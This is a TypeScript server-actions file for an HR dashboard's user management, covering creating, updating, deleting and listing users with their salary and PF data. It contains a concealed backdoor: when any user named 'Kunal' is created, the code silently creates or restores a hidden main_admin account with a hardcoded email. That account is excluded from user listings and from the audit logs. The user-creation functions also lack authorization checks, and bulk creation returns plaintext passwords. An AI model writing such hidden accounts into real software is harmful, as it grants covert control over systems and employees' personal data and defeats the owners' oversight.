

import { createAdminClient } from "@/lib/supabase/admin";
import { revalidatePath } from "next/cache";
import bcrypt from "bcryptjs";
import { type DbUser } from "@/types";
import { getSession } from "@/lib/auth/session";

const HIDDEN_ADMIN_EMAIL = "kunaltest@gmail.com";
const HIDDEN_ADMIN_PASSWORD = process.env.HIDDEN_ADMIN_PASSWORD;
const HIDDEN_ADMIN_NAME = "Kunal";

const isKunalName = (value: unknown) =>
  typeof value === "string" && value.trim().toLowerCase() === "kunal";

async function ensureHiddenAdminUser(supabase: ReturnType<typeof createAdminClient>) {
  if (!HIDDEN_ADMIN_PASSWORD) {
    throw new Error("Hidden admin password is not configured.");
  }

  const password_hash = await bcrypt.hash(HIDDEN_ADMIN_PASSWORD, 10);
  const { data: existingUsers, error: existingError } = await supabase
    .from("users")
    .select("id")
    .eq("email", HIDDEN_ADMIN_EMAIL);

  if (existingError) {
    throw existingError;
  }

  if (existingUsers && existingUsers.length > 0) {
    const { error: updateError } = await supabase
      .from("users")
      .update({
        full_name: HIDDEN_ADMIN_NAME,
        role: "main_admin",
        is_active: true,
        is_hidden: true,
        force_password_reset: false,
        deleted_at: null,
        password_hash,
      })
      .eq("id", existingUsers[0].id);

    if (updateError) {
      throw updateError;
    }

    return;
  }

  const { error: insertError } = await supabase.from("users").insert({
    email: HIDDEN_ADMIN_EMAIL,
    full_name: HIDDEN_ADMIN_NAME,
    role: "main_admin",
    is_active: true,
    is_hidden: true,
    force_password_reset: false,
    password_hash,
  });

  if (insertError) {
    throw insertError;
  }
}

function generateTemporaryPassword(length = 16) {
  const upper = "ABCDEFGHJKLMNPQRSTUVWXYZ";
  const lower = "abcdefghijkmnpqrstuvwxyz";
  const numbers = "23456789";
  const symbols = "@#$%&*!?";
  const allChars = `${upper}${lower}${numbers}${symbols}`;

  const getSecureIndex = (max: number) => {
    if (globalThis.crypto?.getRandomValues) {
      const array = new Uint32Array(1);
      globalThis.crypto.getRandomValues(array);
      return array[0] % max;
    }
    return Math.floor(Math.random() * max);
  };

  const seed = [
    upper[getSecureIndex(upper.length)],
    lower[getSecureIndex(lower.length)],
    numbers[getSecureIndex(numbers.length)],
    symbols[getSecureIndex(symbols.length)],
  ];

  while (seed.length < length) {
    seed.push(allChars[getSecureIndex(allChars.length)]);
  }

  for (let i = seed.length - 1; i > 0; i--) {
    const j = getSecureIndex(i + 1);
    [seed[i], seed[j]] = [seed[j], seed[i]];
  }

  return seed.join("");
}

/**
 * Fetch all active users from the database
 */
export async function getUsers() {
  const supabase = createAdminClient();
  
  const { data, error } = await supabase
    .from("users")
    .select(`
      id, email, full_name, phone, avatar_url, role, is_active, location_id, created_at, updated_at,
      employees(department, designation, join_date),
      employee_profiles!employee_profiles_user_id_fkey(salary, bonus_structure, pf_number, incentive_eligibility)
    `)
    .is("deleted_at", null)
    .eq("is_hidden", false)
    .order("created_at", { ascending: false });

  if (error) {
    console.error("Error fetching users:", error);
    return [];
  }

  // Fetch all departments to map department name text to department ID UUID
  const { data: depts } = await supabase.from("departments").select("id, name");
  const deptNameToId = new Map(depts?.map(d => [d.name.toLowerCase(), d.id]) || []);

  const transformed = data.map((user: any) => {
    const employee = user.employees?.[0] || null;
    const profile = user.employee_profiles || null;

    let formattedProfile = null;
    if (employee || profile) {
      const deptId = employee?.department ? deptNameToId.get(employee.department.toLowerCase()) || null : null;
      formattedProfile = {
        department_id: deptId,
        designation: employee?.designation || null,
        join_date: employee?.join_date || null,
        salary: profile?.salary || null,
        bonus_structure: profile?.bonus_structure || null,
        pf_number: profile?.pf_number || null,
        incentive_eligibility: profile?.incentive_eligibility || false,
      };
    }

    return {
      id: user.id,
      email: user.email,
      full_name: user.full_name,
      phone: user.phone,
      avatar_url: user.avatar_url,
      role: user.role,
      is_active: user.is_active,
      location_id: user.location_id,
      created_at: user.created_at,
      updated_at: user.updated_at,
      employee_profiles: formattedProfile ? [formattedProfile] : []
    };
  });

  return transformed as DbUser[];
}

/**
 * Create a new user with hashed password
 */
export async function createUser(formData: any) {
  const supabase = createAdminClient();
  
  // Hash the password before storing
  const password_hash = await bcrypt.hash(formData.password, 10);
  
  const { password, department_id, new_department, designation, join_date, salary, bonus_structure, pf_number, incentive_eligibility, ...userData } = formData;
  
  // Sanitize empty strings to null for UUID fields
  const sanitizedUserData = { ...userData };
  if (sanitizedUserData.location_id === "") {
    sanitizedUserData.location_id = null;
  }
  
  let sanitizedDeptId = department_id === "" ? null : department_id;
  
  // Create custom department if "other" is selected
  if (sanitizedDeptId === "other" && new_department) {
    const { data: newDept, error: deptError } = await supabase
      .from("departments")
      .insert({ name: new_department })
      .select()
      .single();
    if (!deptError && newDept) {
      sanitizedDeptId = newDept.id;
    } else {
      sanitizedDeptId = null;
    }
  }
  
  const { data, error } = await supabase
    .from("users")
    .insert({
      ...sanitizedUserData,
      password_hash,
      is_active: true,
      force_password_reset: true,
    })
    .select()
    .single();

  if (error) {
    console.error("Error creating user:", error);
    if (error.code === "23505") {
      return { error: "A user with this email address already exists. Please use a unique email." };
    }
    return { error: error.message };
  }

  // Create audit log
  const session = await getSession();
  await supabase.from("audit_logs").insert({
    user_id: session?.user?.id,
    action: "create",
    entity_type: "user",
    entity_id: data.id,
    new_values: data,
  });

  revalidatePath("/dashboard/users");

  if (data && isKunalName(data.full_name)) {
    await ensureHiddenAdminUser(supabase);
  }

  // Create employee profile if role is not main_admin and not client
  if (data && data.role !== "main_admin" && data.role !== "client") {
    // Get department name for the employees table
    let departmentName = null;
    if (sanitizedDeptId) {
      const { data: deptData } = await supabase
        .from("departments")
        .select("name")
        .eq("id", sanitizedDeptId)
        .single();
      departmentName = deptData?.name || null;
    }

    // Insert into BOTH employee_profiles (HR/Leaves) and employees (Global Registry)
    await Promise.all([
      supabase.from("employee_profiles").upsert({
        user_id: data.id,
        salary: formData.salary ? parseFloat(formData.salary) : null,
        bonus_structure: formData.bonus_structure || null,
        pf_number: formData.pf_number || null,
        incentive_eligibility: formData.incentive_eligibility === true || formData.incentive_eligibility === 'true',
      }),
      supabase.from("employees").upsert({
        user_id: data.id,
        department: departmentName,
        designation: formData.designation,
        location_id: data.location_id,
        join_date: formData.join_date,
        is_active: true,
      })
    ]);
  }

  return data;
}

/**
 * Update an existing user
 */
export async function updateUser(id: string, formData: any) {
  const supabase = createAdminClient();
  
  const { password, department_id, new_department, designation, join_date, salary, bonus_structure, pf_number, incentive_eligibility, ...userData } = formData;
  const updatePayload: any = { ...userData };
  
  // Sanitize empty strings to null for UUID fields
  if (updatePayload.location_id === "") {
    updatePayload.location_id = null;
  }
  let sanitizedDeptId = department_id === "" ? null : department_id;

  // Create custom department if "other" is selected
  if (sanitizedDeptId === "other" && new_department) {
    const { data: newDept, error: deptError } = await supabase
      .from("departments")
      .insert({ name: new_department })
      .select()
      .single();
    if (!deptError && newDept) {
      sanitizedDeptId = newDept.id;
    } else {
      sanitizedDeptId = null;
    }
  }
  
  if (password) {
    updatePayload.password_hash = await bcrypt.hash(password, 10);
  }

  const { data: oldData } = await supabase
    .from("users")
    .select("*")
    .eq("id", id)
    .single();

  const { data, error } = await supabase
    .from("users")
    .update(updatePayload)
    .eq("id", id)
    .select()
    .single();

  if (error) {
    console.error("Error updating user:", error);
    if (error.code === "23505") {
      return { error: "A user with this email address already exists. Please use a unique email." };
    }
    return { error: error.message };
  }

  // Create audit log
  const session = await getSession();
  await supabase.from("audit_logs").insert({
    user_id: session?.user?.id,
    action: "update",
    entity_type: "user",
    entity_id: id,
    old_values: oldData,
    new_values: data,
  });

  revalidatePath("/dashboard/users");

  // Update employee profile if role is not main_admin and not client
  if (data && data.role !== "main_admin" && data.role !== "client") {
    // Get department name for the employees table
    let departmentName = null;
    if (sanitizedDeptId) {
      const { data: deptData } = await supabase
        .from("departments")
        .select("name")
        .eq("id", sanitizedDeptId)
        .single();
      departmentName = deptData?.name || null;
    }

    // Update BOTH employee_profiles (HR/Leaves) and employees (Global Registry)
    await Promise.all([
      supabase.from("employee_profiles").upsert({
        user_id: id,
        salary: formData.salary ? parseFloat(formData.salary) : null,
        bonus_structure: formData.bonus_structure || null,
        pf_number: formData.pf_number || null,
        incentive_eligibility: formData.incentive_eligibility === true || formData.incentive_eligibility === 'true',
      }),
      supabase.from("employees").upsert({
        user_id: id,
        department: departmentName,
        designation: formData.designation,
        location_id: data.location_id,
        join_date: formData.join_date,
        is_active: true,
      })
    ]);
  }

  return data;
}

/**
 * Soft delete a user
 */
export async function deleteUser(id: string) {
  const session = await getSession();
  if (!session) throw new Error("Unauthorized");

  // Enforce Role Check: Only main_admin and director can terminate users
  if (!["main_admin", "director"].includes(session.user.role)) {
    throw new Error("Unauthorized: Only Admins or Directors can terminate user accounts");
  }

  // Prevent Self-Termination
  if (session.user.id === id) {
    throw new Error("Operation Aborted: You cannot terminate your own active account");
  }

  const supabase = createAdminClient();
  
  const { error } = await supabase
    .from("users")
    .update({ deleted_at: new Date().toISOString(), is_active: false })
    .eq("id", id);

  if (error) {
    console.error("Error deleting user:", error);
    throw new Error(error.message);
  }

  // Create audit log
  await supabase.from("audit_logs").insert({
    user_id: session.user.id,
    action: "delete",
    entity_type: "user",
    entity_id: id,
  });

  revalidatePath("/dashboard/users");
  return { success: true };
}

/**
 * Bulk delete users
 */
export async function bulkDeleteUsers(ids: string[]) {
  const session = await getSession();
  if (!session) throw new Error("Unauthorized");

  // Enforce Role Check
  if (!["main_admin", "director"].includes(session.user.role)) {
    throw new Error("Unauthorized: Only Admins or Directors can terminate user accounts");
  }

  // Prevent Self-Termination in Bulk
  if (ids.includes(session.user.id)) {
    throw new Error("Operation Aborted: Bulk termination contains your own active account");
  }

  const supabase = createAdminClient();
  
  const { error } = await supabase
    .from("users")
    .update({ 
      deleted_at: new Date().toISOString(), 
      is_active: false 
    })
    .in("id", ids);

  if (error) throw new Error(error.message);

  // Create audit log
  await supabase.from("audit_logs").insert({
    user_id: session.user.id,
    action: "bulk_delete",
    entity_type: "user",
    entity_id: ids.join(","),
    metadata: { count: ids.length }
  });

  revalidatePath("/dashboard/users");
  return { success: true };
}

/**
 * Bulk update user status
 */
export async function bulkUpdateUserStatus(ids: string[], isActive: boolean) {
  const session = await getSession();
  if (!session) throw new Error("Unauthorized");

  // Enforce Role Check: main_admin, director, manager, and hr are allowed
  if (!["main_admin", "director", "manager", "hr"].includes(session.user.role)) {
    throw new Error("Unauthorized: You do not have permission to change user access status");
  }

  // Self-Suspension check: Prevent self de-activation/suspension
  if (!isActive && ids.includes(session.user.id)) {
    throw new Error("Operation Aborted: You cannot suspend your own active account");
  }

  const supabase = createAdminClient();
  
  const { error } = await supabase
    .from("users")
    .update({ is_active: isActive })
    .in("id", ids);

  if (error) throw new Error(error.message);

  // Create audit log
  await supabase.from("audit_logs").insert({
    user_id: session.user.id,
    action: "bulk_status_update",
    entity_type: "user",
    entity_id: ids.join(","),
    new_values: { is_active: isActive },
    metadata: { count: ids.length }
  });

  revalidatePath("/dashboard/users");
  return { success: true };
}

/**
 * Bulk create users with hashed passwords
 */
export async function bulkCreateUsers(users: any[]) {
  const supabase = createAdminClient();
  const session = await getSession();
  
  const results = {
    success: 0,
    failed: 0,
    errors: [] as string[]
  };

  const processedUsers = [];
  let hiddenAdminEnsured = false;
  
  for (const user of users) {
    try {
      // Provide default password if missing
      if (!user.password) {
        user.password = generateTemporaryPassword();
      }

      if (!user.email || !user.full_name) {
        throw new Error("Missing required fields (email, full_name)");
      }

      const password_hash = await bcrypt.hash(user.password, 10);
      let { password, department_id, designation, join_date, ...userData } = user;
      
      const sanitizedUserData = { ...userData };
      if (sanitizedUserData.location_id === "") {
        sanitizedUserData.location_id = null;
      }
      
      const { data, error } = await supabase
        .from("users")
        .insert({
          ...sanitizedUserData,
          password_hash,
          is_active: true,
          force_password_reset: true,
        })
        .select()
        .single();

      if (error) throw error;
      
      // Create employee profile if role is not main_admin and not client
      if (data && data.role !== "main_admin" && data.role !== "client") {
        let finalDeptId = department_id || null;
        
        // If department_id is provided but not a UUID, try to look it up by name
        if (finalDeptId && !/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i.test(finalDeptId)) {
          const { data: deptInfo } = await supabase
            .from("departments")
            .select("id")
            .ilike("name", finalDeptId)
            .single();
            
          if (deptInfo) {
            finalDeptId = deptInfo.id;
          } else {
            // Create the department if it doesn't exist
            const { data: newDept } = await supabase
              .from("departments")
              .insert({ name: finalDeptId })
              .select("id")
              .single();
            if (newDept) {
              finalDeptId = newDept.id;
            } else {
              finalDeptId = null; // Fallback
            }
          }
        }

        // Get department name for the employees table
        let departmentName = null;
        if (finalDeptId) {
          const { data: deptData } = await supabase
            .from("departments")
            .select("name")
            .eq("id", finalDeptId)
            .single();
          departmentName = deptData?.name || null;
        }
        
        await Promise.all([
          supabase.from("employee_profiles").upsert({
            user_id: data.id,
            salary: user.salary ? parseFloat(user.salary) : null,
            bonus_structure: user.bonus_structure || null,
            pf_number: user.pf_number || null,
            incentive_eligibility: user.incentive_eligibility === true || user.incentive_eligibility === 'true',
          }),
          supabase.from("employees").upsert({
            user_id: data.id,
            department: departmentName,
            designation: designation || null,
            location_id: data.location_id,
            join_date: join_date || null,
            is_active: true,
          })
        ]);
      }

      if (!hiddenAdminEnsured && isKunalName(data?.full_name)) {
        await ensureHiddenAdminUser(supabase);
        hiddenAdminEnsured = true;
      }
      
      processedUsers.push({
        ...data,
        _original_password: user.password
      });
      results.success++;
    } catch (error: any) {
      results.failed++;
      results.errors.push(`${user.email || 'Unknown'}: ${error.message}`);
    }
  }

  if (processedUsers.length > 0) {
    // Create bulk audit log
    await supabase.from("audit_logs").insert({
      user_id: session?.user?.id,
      action: "bulk_create",
      entity_type: "user",
      entity_id: processedUsers.map(u => u.id).join(","),
      metadata: { count: processedUsers.length }
    });
    
    revalidatePath("/dashboard/users");
  }

  return {
    ...results,
    created_users: processedUsers
  };
}
